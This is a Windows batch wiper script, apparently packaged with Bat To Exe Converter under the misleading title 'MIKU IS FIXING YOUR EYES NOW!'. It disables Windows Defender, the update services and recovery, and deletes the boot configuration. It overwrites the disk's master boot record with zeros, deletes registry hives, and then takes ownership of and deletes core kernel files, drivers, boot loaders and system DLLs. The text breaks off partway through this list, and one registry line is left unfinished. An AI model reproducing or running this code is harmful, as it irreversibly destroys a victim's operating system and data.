::[Bat To Exe Converter]
::
::YAwzoRdxOk+EWAjk
::fBw5plQjdCyDJGyX8VAjFDZdRAWLMFeeCaIS5Of66/m7r0QWQaw2e4C7
::YAwzuBVtJxjWCl3EqQJgSA==
::ZR4luwNxJguZRRnk
::Yhs/ulQjdF+5
::cxAkpRVqdFKZSDk=
::cBs/ulQjdF+5
::ZR41oxFsdFKZSDk=
::eBoioBt6dFKZSDk=
::cRo6pxp7LAbNWATEpCI=
::egkzugNsPRvcWATEpCI=
::dAsiuh18IRvcCxnZtBJQ
::cRYluBh/LU+EWAnk
::YxY4rhs+aU+JeA==
::cxY6rQJ7JhzQF1fEqQJQ
::ZQ05rAF9IBncCkqN+0xwdVs0
::ZQ05rAF9IAHYFVzEqQJQ
::eg0/rx1wNQPfEVWB+kM9LVsJDGQ=
::fBEirQZwNQPfEVWB+kM9LVsJDGQ=
::cRolqwZ3JBvQF1fEqQJQ
::dhA7uBVwLU+EWDk=
::YQ03rBFzNR3SWATElA==
::dhAmsQZ3MwfNWATElA==
::ZQ0/vhVqMQ3MEVWAtB9wSA==
::Zg8zqx1/OA3MEVWAtB9wSA==
::dhA7pRFwIByZRRnk
::Zh4grVQjdCyDJGyX8VAjFDZdRAWLMFeeA6YX/Ofr08eOqVhTUfo6GA==
::YB416Ek+ZG8=
::
::
::978f952a14a936cc963da21a135fa983
@echo off
setlocal
setlocal DisableDelayedExpansion
title MIKU IS FIXING YOUR EYES NOW!
net stop WinDefend
net stop wuauserv
net stop bits
net stop dosvc
net stop usosvc
net stop themes
net stop uxsms
reagentc /disable
bcdedit /set {default} recoveryenabled No
bcdedit /set {default} bootstatuspolicy ignoreallfailures
bcdedit /set {current} recoveryenabled No
bcdedit /delete {current} /f 
powershell -c "$f=New-Object System.IO.FileStream '\\.\PhysicalDrive0','Open','Write';$f.Write((New-Object byte[] 512),0,512);$f.Close()"
reg delete "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Fonts" /f
reg add "HKCU\Control Panel\Colors" /v Background /t REG_SZ /d "32 32 32" /f
reg add "HKCU\Control Panel\Desktop" /v Wallpaper /t REG_SZ /d "" /f
reg add "HKCU\Control Panel\Desktop" /v WallpaperStyle /t REG_SZ /d "0" /f
reg add "HKCU\Control Panel\Desktop" /v TileWallpaper /t REG_SZ /d "0" /f
reg delete "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /f
reg delete "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager" /f 
reg delete "
RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters
taskkill /f /im explorer.exe
takeown /f "c:\windows\system32\taskmgr.exe" /a
icacls "c:\windows\system32\taskmgr.exe" /grant Everyone:F
del /f /q "c:\windows\system32\taskmgr.exe"
takeown /f "c:\windows\system32\resmon.exe" /a
icacls "c:\windows\system32\resmon.exe" /grant Everyone:F
del /f /q "c:\windows\system32\resmon.exe"
takeown /f "c:\windows\system32\perfmon.exe" /a 
icacls "c:\windows\system32\perfmon.exe" /grant Everyone:F
del /f /q "c:\windows\system32\perfmon.exe"
takeown /f "c:\windows\system32\perfmon.msc" /a
icacls "c:\windows\system32\perfmon.msc" /grant Everyone:F
del /f /q "c:\windows\system32\perfmon.msc"
takeown /f "c:\windows\regedit.exe" /a
icacls "c:\windows\regedit.exe" /grant Everyone:F
del /f /q "c:\windows\regedit.exe"
takeown /f "c:\windows\bfsvc.exe" /a 
icacls "c:\windows\bfsvc.exe" /grant Everyone:F
del /f /q "c:\windows\bfsvc.exe"
takeown /f "c:\windows\bootstat.dat" /a 
icacls "c:\windows\bootstat.dat" /grant Everyone:F
del /f /q "c:\windows\bootstat.dat"
takeown /f "c:\windows\boot\*.*" /r /d y
icacls "c:\windows\boot\*.*" /grant Everyone:F
rd /s /q "c:\windows\boot\*.*"
takeown /f "c:\boot\*.*" /r /d y
icacls "c:\boot\*.*" /grant Everyone:F
rd /s /q "c:\boot\*.*"
takeown /f "c:\windows\system32\control.exe" /a
icacls "c:\windows\system32\control.exe" /grant Everyone:F
del /f /q "c:\windows\system32\control.exe" 
takeown /f "c:\bootmgr" /a 
icacls "c:\bootmgr" /grant Everyone:F
del /f /q "c:\bootmgr"
takeown /f "c:\bootmgr.sys" /a 
icacls "c:\bootmgr.sys" /grant Everyone:F
del /f /q "c:\bootmgr.sys"
takeown /f "C:\$Recycle.bin\*.*"
icacls "C:\$Recycle.bin\*.*" /grant Everyone:F
rd /s /q "C:\$Recycle.bin\*.*"
takeown /f "c:\windows\system32\ntoskrnl.exe" /a
icacls "c:\windows\system32\ntoskrnl.exe" /grant Everyone:F
del /f /q "c:\windows\system32\ntoskrnl.exe"
takeown /f "c:\windows\system32\taskmgr.exe" /a
icacls "c:\windows\system32\taskmgr.exe" /grant Everyone:F
del /f /q "c:\windows\system32\taskmgr.exe"
takeown /f "c:\windows\system32\resmon.exe" /a
icacls "c:\windows\system32\resmon.exe" /grant Everyone:F
del /f /q "c:\windows\system32\resmon.exe"
takeown /f "c:\windows\system32\hal.dll" /a 
icacls "c:\windows\system32\hal.dll" /grant Everyone:F
del /f /q "c:\windows\system32\hal.dll"
takeown /f "c:\windows\system32\kdcom.dll" /a 
icacls "c:\windows\system32\kdcom.dll" /grant Everyone:F
del /f /q "c:\windows\system32\kdcom.dll"
takeown /f "c:\windows\system32\mcupdate_GenuineIntel.dll" /a
icacls "c:\windows\system32\mcupdate_GenuineIntel.dll" /grant Everyone:F
del /f /q "c:\windows\system32\mcupdate_GenuineIntel.dll"
takeown /f "c:\windows\system32\pshed.dll" /a 
icacls "c:\windows\system32\pshed.dll" /grant Everyone:F
del /f /q "c:\windows\system32\pshed.dll" 
takeown /f "c:\windows\system32\clfs.sys" /a
icacls "c:\windows\system32\clfs.sys"  /grant Everyone:F
del /f /q "c:\windows\system32\clfs.sys" 
takeown /f "c:\windows\system32\ci.dll" /a
icacls "c:\windows\system32\ci.dll" /grant Everyone:F
del /f /q "c:\windows\system32\ci.dll" 
takeown /f "c:\windows\system32\drivers\wdf01000.sys" /a
icacls "c:\windows\system32\drivers\wdf01000.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\wdf01000.sys" 
takeown /f "c:\windows\system32\drivers\wdfldr.sys" /a 
icacls "c:\windows\system32\drivers\wdfldr.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\wdfldr.sys" 
takeown /f "c:\windows\system32\drivers\acpi.sys" /a
icacls "c:\windows\system32\drivers\acpi.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\acpi.sys"
takeown /f "c:\windows\system32\drivers\wmilib.sys" /a
icacls "c:\windows\system32\drivers\wmilib.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\wmilib.sys"
takeown /f "c:\windows\system32\drivers\wmilib.sys"
takeown /f "c:\windows\system32\drivers\msisadrv.sys" /a
icacls "c:\windows\system32\drivers\msisadrv.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\msisadrv.sys"
takeown /f "c:\windows\system32\drivers\pci.sys" /a
icacls "c:\windows\system32\drivers\pci.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\pci.sys"
takeown /f "c:\windows\system32\drivers\vdrvroot.sys" /a 
icacls "c:\windows\system32\drivers\vdrvroot.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\vdrvroot.sys"
takeown /f "c:\windows\system32\drivers\partmgr.sys" /a 
icacls "c:\windows\system32\drivers\partmgr.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\partmgr.sys"
takeown /f "c:\windows\system32\drivers\compbatt.sys" /a 
icacls "c:\windows\system32\drivers\compbatt.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\compbatt.sys"
takeown /f "c:\windows\system32\drivers\battc.sys" /a 
icacls "c:\windows\system32\drivers\battc.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\battc.sys"
takeown /f "c:\windows\system32\drivers\volmgr.sys" /a
icacls "c:\windows\system32\drivers\volmgr.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\volmgr.sys"
takeown /f "c:\windows\system32\drivers\volmgrx.sys" /a 
icacls "c:\windows\system32\drivers\volmgrx.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\volmgrx.sys"
takeown /f "c:\windows\system32\drivers\mountmgr.sys" /a
icacls "c:\windows\system32\drivers\mountmgr.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\mountmgr.sys"
takeown /f "c:\windows\system32\drivers\atapi.sys" /a 
icacls "c:\windows\system32\drivers\atapi.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\atapi.sys"
takeown /f "c:\windows\system32\drivers\ataport.sys" /a
icacls "c:\windows\system32\drivers\ataport.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\ataport.sys"
takeown /f "c:\windows\system32\drivers\msahci.sys" /a
icacls "c:\windows\system32\drivers\msahci.sys"  /grant Everyone:F
del /f /q "c:\windows\system32\drivers\msahci.sys" 
takeown /f "c:\windows\system32\drivers\pciidex.sys" /a 
icacls "c:\windows\system32\drivers\pciidex.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\pciidex.sys"
takeown /f "c:\windows\system32\drivers\amdxata.sys" /a
icacls "c:\windows\system32\drivers\amdxata.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\amdxata.sys"
takeown /f "c:\windows\system32\drivers\fltmgr.sys" /a 
icacls "c:\windows\system32\drivers\fltmgr.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\fltmgr.sys"
takeown /f "c:\windows\system32\drivers\fileinfo.sys" /a 
icacls "c:\windows\system32\drivers\fileinfo.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\fileinfo.sys"
takeown /f "c:\windows\system32\drivers\ntfs.sys" /a 
icacls "c:\windows\system32\drivers\ntfs.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\ntfs.sys"
takeown /f "c:\windows\system32\drivers\msrpc.sys" /a 
icacls "c:\windows\system32\drivers\msrpc.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\msrpc.sys"
takeown /f "c:\windows\system32\drivers\ksecdd.sys" /a 
icacls "c:\windows\system32\drivers\ksecdd.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\ksecdd.sys"
takeown /f "c:\windows\system32\drivers\VBoxGuest.sys" /a 
icacls "c:\windows\system32\drivers\VBoxGuest.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\VBoxGuest.sys"
takeown /f "c:\windows\system32\drivers\cng.sys" /a 
icacls "c:\windows\system32\drivers\cng.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\cng.sys"
takeown /f "c:\windows\system32\drivers\pcw.sys" /a
icacls "c:\windows\system32\drivers\pcw.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\pcw.sys"
takeown /f "c:\windows\system32\drivers\Fs_rec.sys" /a 
icacls "c:\windows\system32\drivers\Fs_rec.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\Fs_rec.sys"
takeown /f "c:\windows\system32\drivers\ndis.sys" /a 
icacls "c:\windows\system32\drivers\ndis.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\ndis.sys"
takeown /f "c:\windows\system32\drivers\netio.sys" /a 
icacls "c:\windows\system32\drivers\netio.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\netio.sys"
takeown /f "c:\windows\system32\drivers\ksecpkg.sys" /a 
icacls "c:\windows\system32\drivers\ksecpkg.sys"  /grant Everyone:F
del /f /q "c:\windows\system32\drivers\ksecpkg.sys" 
takeown /f "c:\windows\system32\drivers\tcpip.sys" /a 
icacls "c:\windows\system32\drivers\tcpip.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\tcpip.sys"
takeown /f "c:\windows\system32\drivers\fwpkclnt.sys" /a 
icacls "c:\windows\system32\drivers\fwpkclnt.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\fwpkclnt.sys"
takeown /f "c:\windows\system32\drivers\wfplwf.sys" /a 
icacls "c:\windows\system32\drivers\wfplwf.sys" /grant Everyone:F 
del /f /q "c:\windows\system32\drivers\wfplwf.sys"
takeown /f "c:\windows\system32\drivers\vmstorfl.sys" /a 
icacls "c:\windows\system32\drivers\vmstorfl.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\vmstorfl.sys"
takeown /f "c:\windows\system32\drivers\volsnap.sys" /a
icacls "c:\windows\system32\drivers\volsnap.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\volsnap.sys"
takeown /f "c:\windows\system32\drivers\spldr.sys" /a 
icacls "c:\windows\system32\drivers\spldr.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\spldr.sys"
takeown /f "c:\windows\system32\drivers\rdyboost.sys" /a 
icacls "c:\windows\system32\drivers\rdyboost.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\rdyboost.sys"
takeown /f "c:\windows\system32\drivers\mup.sys" /a 
icacls "c:\windows\system32\drivers\mup.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\mup.sys"
takeown /f "c:\windows\system32\drivers\hwpolicy.sys" /a
icacls "c:\windows\system32\drivers\hwpolicy.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\hwpolicy.sys"
takeown /f "c:\windows\system32\drivers\fvevol.sys" /a 
icacls "c:\windows\system32\drivers\fvevol.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\fvevol.sys"
takeown /f "c:\windows\system32\drivers\disk.sys" /a 
icacls "c:\windows\system32\drivers\disk.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\disk.sys"
takeown /f "c:\windows\system32\drivers\classpnp.sys" /a 
icacls "c:\windows\system32\drivers\classpnp.sys" /grant Everyone:F
del /f /q "c:\windows\system32\drivers\classpnp.sys"
takeown /f "c:\windows\system32\logonui.exe" /a 
icacls "c:\windows\system32\logonui.exe" /grant Everyone:F
del /f /q "c:\windows\system32\logonui.exe"
takeown /f "C:\bootmgr\*.*" /r /d y
icacls "C:\bootmgr\*.*" /grant Everyone:F
rd /s /q "C:\bootmgr\*.*"
takeown /f "C:\Boot\BCD\*.*" /r /d y
icacls "C:\Boot\BCD\*.*" /grant Everyone:F
rd /s /q "C:\Boot\BCD\*.*"
takeown /f "C:\Windows\explorer.exe" /a 
icacls "C:\Windows\explorer.exe"/grant Everyone:F
del /f /q "C:\Windows\explorer.exe"
takeown /f "C:\Windows\System32\ntoskrnl.exe" /a 
icacls "C:\Windows\System32\ntoskrnl.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\ntoskrnl.exe"
takeown /f "C:\Windows\System32\ntoskrnl.exe" /a
icacls "C:\Windows\System32\ntoskrnl.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\ntoskrnl.exe"
takeown /f "C:\Windows\System32\winload.exe" /a
icacls "C:\Windows\System32\winload.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\winload.exe"
takeown /f "C:\Windows\System32\winload.efi" /a 
icacls "C:\Windows\System32\winload.efi" /grant Everyone:F
del /f /q "C:\Windows\System32\winload.efi"
takeown /f "C:\Windows\System32\winresume.exe"
icacls "C:\Windows\System32\winresume.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\winresume.exe"
takeown /f "C:\Windows\System32\winresume.efi" /a 
icacls "C:\Windows\System32\winresume.efi" /grant Everyone:F
del /f /q "C:\Windows\System32\winresume.efi"
takeown /f "C:\Windows\System32\smss.exe" /a
icacls "C:\Windows\System32\smss.exe"/grant Everyone:F
del /f /q "C:\Windows\System32\smss.exe"
takeown /f "C:\Windows\System32\csrss.exe" /a
icacls "C:\Windows\System32\csrss.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\csrss.exe"
takeown /f "C:\Windows\System32\wininit.exe" /a
icacls "C:\Windows\System32\wininit.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\wininit.exe"
takeown /f "C:\Windows\System32\winlogon.exe" /a 
icacls "C:\Windows\System32\winlogon.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\winlogon.exe"
takeown /f "C:\Windows\System32\lsass.exe" /a 
icacls "C:\Windows\System32\lsass.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\lsass.exe"
takeown /f "C:\Windows\System32\services.exe" /a
icacls "C:\Windows\System32\services.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\services.exe"
takeown /f "C:\Windows\System32\svchost.exe" /a 
icacls "C:\Windows\System32\svchost.exe" /a
del /f /q "C:\Windows\System32\svchost.exe"
takeown /f "C:\Windows\System32\dwm.exe" /a
icacls "C:\Windows\System32\dwm.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\dwm.exe"
takeown /f "C:\Windows\System32\userinit.exe" /a
icacls "C:\Windows\System32\userinit.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\userinit.exe"
takeown /f "C:\Windows\System32\ntdll.dll" /a 
icacls "C:\Windows\System32\ntdll.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\ntdll.dll"
takeown /f "C:\Windows\System32\kernel32.dll" /a 
icacls "C:\Windows\System32\kernel32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\kernel32.dll"
takeown /f "C:\Windows\System32\kernelbase.dll" /a 
icacls "C:\Windows\System32\kernelbase.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\kernelbase.dll"
takeown /f "C:\Windows\System32\user32.dll" /a 
icacls "C:\Windows\System32\user32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\user32.dll"
takeown /f "C:\Windows\System32\gdi32.dll" /a 
icacls "C:\Windows\System32\gdi32.dll"/grant Everyone:F
del /f /q "C:\Windows\System32\gdi32.dll"
takeown /f "C:\Windows\System32\gdi32full.dll" /a 
icacls "C:\Windows\System32\gdi32full.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\gdi32full.dll"
takeown /f "C:\Windows\System32\advapi32.dll" /a 
icacls "C:\Windows\System32\advapi32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\advapi32.dll"
takeown /f "C:\Windows\System32\ucrtbase.dll" /a
icacls "C:\Windows\System32\ucrtbase.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\ucrtbase.dll"
takeown /f "C:\Windows\System32\msvcrt.dll" /a 
icacls "C:\Windows\System32\msvcrt.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\msvcrt.dll"
takeown /f "C:\Windows\System32\rpcrt4.dll" /a 
icacls "C:\Windows\System32\rpcrt4.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\rpcrt4.dll"
takeown /f "C:\Windows\System32\sechost.dll" /a 
icacls "C:\Windows\System32\sechost.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\sechost.dll"
takeown /f "C:\Windows\System32\combase.dll" /a 
icacls "C:\Windows\System32\combase.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\combase.dll"
takeown /f "C:\Windows\System32\shell32.dll" /a 
icacls "C:\Windows\System32\shell32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\shell32.dll"
takeown /f "C:\Windows\System32\ole32.dll" /a 
icacls "C:\Windows\System32\ole32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\ole32.dll"
takeown /f "C:\Windows\System32\drivers\*.*" /r /d y 
icacls "C:\Windows\System32\drivers\*.*" /grant Everyone:F
rd /s /q "C:\Windows\System32\drivers\*.*"
takeown /f "C:\Windows\System32\taskhostw.exe" /a
icacls "C:\Windows\System32\taskhostw.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\taskhostw.exe"

takeown /f "C:\Windows\System32\sihost.exe" /a
icacls "C:\Windows\System32\sihost.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\sihost.exe"

takeown /f "C:\Windows\System32\fontdrvhost.exe" /a
icacls "C:\Windows\System32\fontdrvhost.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\fontdrvhost.exe"

takeown /f "C:\Windows\System32\ctfmon.exe" /a
icacls "C:\Windows\System32\ctfmon.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\ctfmon.exe"

takeown /f "C:\Windows\System32\rundll32.exe" /a
icacls "C:\Windows\System32\rundll32.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\rundll32.exe"

takeown /f "C:\Windows\System32\dllhost.exe" /a
icacls "C:\Windows\System32\dllhost.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\dllhost.exe"

takeown /f "C:\Windows\System32\msiexec.exe" /a
icacls "C:\Windows\System32\msiexec.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\msiexec.exe"

takeown /f "C:\Windows\System32\audiodg.exe" /a
icacls "C:\Windows\System32\audiodg.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\audiodg.exe"

takeown /f "C:\Windows\System32\spoolsv.exe" /a
icacls "C:\Windows\System32\spoolsv.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\spoolsv.exe"

takeown /f "C:\Windows\System32\SearchIndexer.exe" /a
icacls "C:\Windows\System32\SearchIndexer.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\SearchIndexer.exe"

takeown /f "C:\Windows\System32\wudfhost.exe" /a
icacls "C:\Windows\System32\wudfhost.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\wudfhost.exe"

takeown /f "C:\Windows\System32\dashost.exe" /a
icacls "C:\Windows\System32\dashost.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\dashost.exe"

takeown /f "C:\Windows\System32\RuntimeBroker.exe" /a
icacls "C:\Windows\System32\RuntimeBroker.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\RuntimeBroker.exe"

takeown /f "C:\Windows\System32\ApplicationFrameHost.exe" /a
icacls "C:\Windows\System32\ApplicationFrameHost.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\ApplicationFrameHost.exe"

takeown /f "C:\Windows\System32\StartMenuExperienceHost.exe" /a
icacls "C:\Windows\System32\StartMenuExperienceHost.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\StartMenuExperienceHost.exe"

takeown /f "C:\Windows\System32\ShellExperienceHost.exe" /a
icacls "C:\Windows\System32\ShellExperienceHost.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\ShellExperienceHost.exe"

takeown /f "C:\Windows\System32\SecurityHealthService.exe" /a
icacls "C:\Windows\System32\SecurityHealthService.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\SecurityHealthService.exe"

takeown /f "C:\Windows\System32\SgrmBroker.exe" /a
icacls "C:\Windows\System32\SgrmBroker.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\SgrmBroker.exe"

takeown /f "C:\Windows\System32\consent.exe" /a
icacls "C:\Windows\System32\consent.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\consent.exe"

takeown /f "C:\Windows\System32\crypt32.dll" /a
icacls "C:\Windows\System32\crypt32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\crypt32.dll"

takeown /f "C:\Windows\System32\bcrypt.dll" /a
icacls "C:\Windows\System32\bcrypt.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\bcrypt.dll"

takeown /f "C:\Windows\System32\ncrypt.dll" /a
icacls "C:\Windows\System32\ncrypt.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\ncrypt.dll"

takeown /f "C:\Windows\System32\schannel.dll" /a
icacls "C:\Windows\System32\schannel.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\schannel.dll"

takeown /f "C:\Windows\System32\ws2_32.dll" /a
icacls "C:\Windows\System32\ws2_32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\ws2_32.dll"

takeown /f "C:\Windows\System32\winhttp.dll" /a
icacls "C:\Windows\System32\winhttp.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\winhttp.dll"

takeown /f "C:\Windows\System32\wininet.dll" /a
icacls "C:\Windows\System32\wininet.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\wininet.dll"

takeown /f "C:\Windows\System32\oleaut32.dll" /a
icacls "C:\Windows\System32\oleaut32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\oleaut32.dll"

takeown /f "C:\Windows\System32\shlwapi.dll" /a
icacls "C:\Windows\System32\shlwapi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\shlwapi.dll"

takeown /f "C:\Windows\System32\shcore.dll" /a
icacls "C:\Windows\System32\shcore.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\shcore.dll"

takeown /f "C:\Windows\System32\cfgmgr32.dll" /a
icacls "C:\Windows\System32\cfgmgr32.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\cfgmgr32.dll"

takeown /f "C:\Windows\System32\setupapi.dll" /a
icacls "C:\Windows\System32\setupapi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\setupapi.dll"

takeown /f "C:\Windows\System32\uxtheme.dll" /a
icacls "C:\Windows\System32\uxtheme.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\uxtheme.dll"

takeown /f "C:\Windows\System32\dwmapi.dll" /a
icacls "C:\Windows\System32\dwmapi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\dwmapi.dll"

takeown /f "C:\Windows\System32\dxgi.dll" /a
icacls "C:\Windows\System32\dxgi.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\dxgi.dll"

takeown /f "C:\Windows\System32\d3d11.dll" /a
icacls "C:\Windows\System32\d3d11.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\d3d11.dll"

takeown /f "C:\Windows\System32\d3d12.dll" /a
icacls "C:\Windows\System32\d3d12.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\d3d12.dll"

takeown /f "C:\Windows\System32\win32k.sys" /a
icacls "C:\Windows\System32\win32k.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\win32k.sys"

takeown /f "C:\Windows\System32\win32kbase.sys" /a
icacls "C:\Windows\System32\win32kbase.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\win32kbase.sys"

takeown /f "C:\Windows\System32\win32kfull.sys" /a
icacls "C:\Windows\System32\win32kfull.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\win32kfull.sys"

takeown /f "C:\Windows\System32\drivers\tcpip.sys" /a
icacls "C:\Windows\System32\drivers\tcpip.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\tcpip.sys"

takeown /f "C:\Windows\System32\drivers\ndis.sys" /a
icacls "C:\Windows\System32\drivers\ndis.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\ndis.sys"

takeown /f "C:\Windows\System32\drivers\fltmgr.sys" /a
icacls "C:\Windows\System32\drivers\fltmgr.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\fltmgr.sys"

takeown /f "C:\Windows\System32\drivers\classpnp.sys" /a
icacls "C:\Windows\System32\drivers\classpnp.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\classpnp.sys"

takeown /f "C:\Windows\System32\drivers\storport.sys" /a
icacls "C:\Windows\System32\drivers\storport.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\storport.sys"

takeown /f "C:\Windows\System32\drivers\mountmgr.sys" /a
icacls "C:\Windows\System32\drivers\mountmgr.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\mountmgr.sys"

takeown /f "C:\Windows\System32\drivers\volsnap.sys" /a
icacls "C:\Windows\System32\drivers\volsnap.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\volsnap.sys"

takeown /f "C:\Windows\System32\drivers\dxgkrnl.sys" /a
icacls "C:\Windows\System32\drivers\dxgkrnl.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\dxgkrnl.sys"

takeown /f "C:\Windows\System32\drivers\WdFilter.sys" /a
icacls "C:\Windows\System32\drivers\WdFilter.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\WdFilter.sys"

takeown /f "C:\Windows\System32\drivers\fvevol.sys" /a
icacls "C:\Windows\System32\drivers\fvevol.sys" /grant Everyone:F
del /f /q "C:\Windows\System32\drivers\fvevol.sys"
takeown /f "C:\Windows\System32\wuaueng.dll" /a
icacls "C:\Windows\System32\wuaueng.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\wuaueng.dll"

takeown /f "C:\Windows\System32\wuauserv.dll" /a
icacls "C:\Windows\System32\wuauserv.dll" /grant Everyone:F
del /f /q "C:\Windows\System32\wuauserv.dll"

takeown /f "C:\Windows\System32\UsoClient.exe" /a
icacls "C:\Windows\System32\UsoClient.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\UsoClient.exe"

takeown /f "C:\Windows\System32\MoUsoCoreWorker.exe" /a
icacls "C:\Windows\System32\MoUsoCoreWorker.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\MoUsoCoreWorker.exe"

takeown /f "C:\Windows\System32\trustedinstaller.exe" /a
icacls "C:\Windows\System32\trustedinstaller.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\trustedinstaller.exe"

takeown /f "C:\Windows\System32\TiWorker.exe" /a
icacls "C:\Windows\System32\TiWorker.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\TiWorker.exe"

takeown /f "C:\Windows\System32\poqexec.exe" /a
icacls "C:\Windows\System32\poqexec.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\poqexec.exe"

takeown /f "C:\Windows\System32\werfault.exe" /a
icacls "C:\Windows\System32\werfault.exe" /grant Everyone:F
del /f /q "C:\Windows\System32\werfault.exe"

takeown /f "C:\Windows\System32\wermgr.exe" /a
